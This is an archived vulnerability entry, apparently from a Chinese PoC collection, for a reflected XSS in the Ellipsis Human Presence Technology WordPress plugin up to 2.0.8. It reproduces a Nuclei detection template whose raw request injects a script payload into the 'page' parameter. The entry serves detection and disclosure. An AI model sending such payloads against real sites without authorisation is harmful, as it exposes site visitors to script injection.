---
title: 'wp-ellipsis-xss: Ellipsis Human Presence Technology <= 2.0.8 - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: wp ellipsis
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-ellipsis-xss.yaml
biupoc_url: https://poc.biu.life/ti/nclyjufhbMq_HnVQua4xHakDtnaklpQgEarf2J7SLEJXXwa40OOSrlwTUsFbmwDSZf8RGby0rrjbv9d-TXJ87C47dHUBH8eAXjuiWEBNSkVOb2z2FtNZvnnKeZSEtjeallY7G9Y
references:
- https://wpscan.com/vulnerability/c0a138d8-93ac-463c-b650-d849352c0b44/
- https://wpscan.com/plugin/ellipsis-human-presence-technology/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ellipsis-human-presence-technology/human-presence-stop-form-spam-without-recaptcha-209-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2019/09/ellipsis-human-xss-2-0-9-ef946fbe
---

# wp-ellipsis-xss: Ellipsis Human Presence Technology <= 2.0.8 - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nclyjufhbMq_HnVQua4xHakDtnaklpQgEarf2J7SLEJXXwa40OOSrlwTUsFbmwDSZf8RGby0rrjbv9d-TXJ87C47dHUBH8eAXjuiWEBNSkVOb2z2FtNZvnnKeZSEtjeallY7G9Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wp ellipsis
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The 'page' GET parameter of the inc/protected-forms-table.php file was affected by a reflected XSS vulnerability.

## PoC

```yaml
id: wp-ellipsis-xss

info:
  name: Ellipsis Human Presence Technology <= 2.0.8 - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The 'page' GET parameter of the inc/protected-forms-table.php file was affected by a reflected XSS vulnerability.
  reference:
    - https://wpscan.com/vulnerability/c0a138d8-93ac-463c-b650-d849352c0b44
    - https://packetstormsecurity.com/files/154393/
    - https://wordpress.org/plugins/ellipsis-human-presence-technology/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/plugins/ellipsis-human-presence-technology/"
  tags: wpscan,packetstorm,wordpress,wp-plugin,ellipsis-human-presence-technology,xss,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/ellipsis-human-presence-technology/inc/protected-forms-table.php?&page=%22%20%3E%3Cscript%3Ealert(document.location)%3C/script%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<script>alert(document.location)</script>'
          - '<form id="protected-forms-table"'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"
# digest: 4a0a004730450220232f1292267050552bac2fa4fb28045b1af4fa62ded83ff73bce671532c3bb2d022100bd89d3acfad55c8bd5f96c0f381f77b8b498839171ea9f63e6061e9f33827f79:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-ellipsis-xss-ellipsis-human-presence-technology-2-0-8-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-ellipsis-xss-ellipsis-human-presence-technology-2-0-8-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-ellipsis-xss.yaml
- https://wpscan.com/vulnerability/c0a138d8-93ac-463c-b650-d849352c0b44/
- https://wpscan.com/plugin/ellipsis-human-presence-technology/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ellipsis-human-presence-technology/human-presence-stop-form-spam-without-recaptcha-209-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2019/09/ellipsis-human-xss-2-0-9-ef946fbe
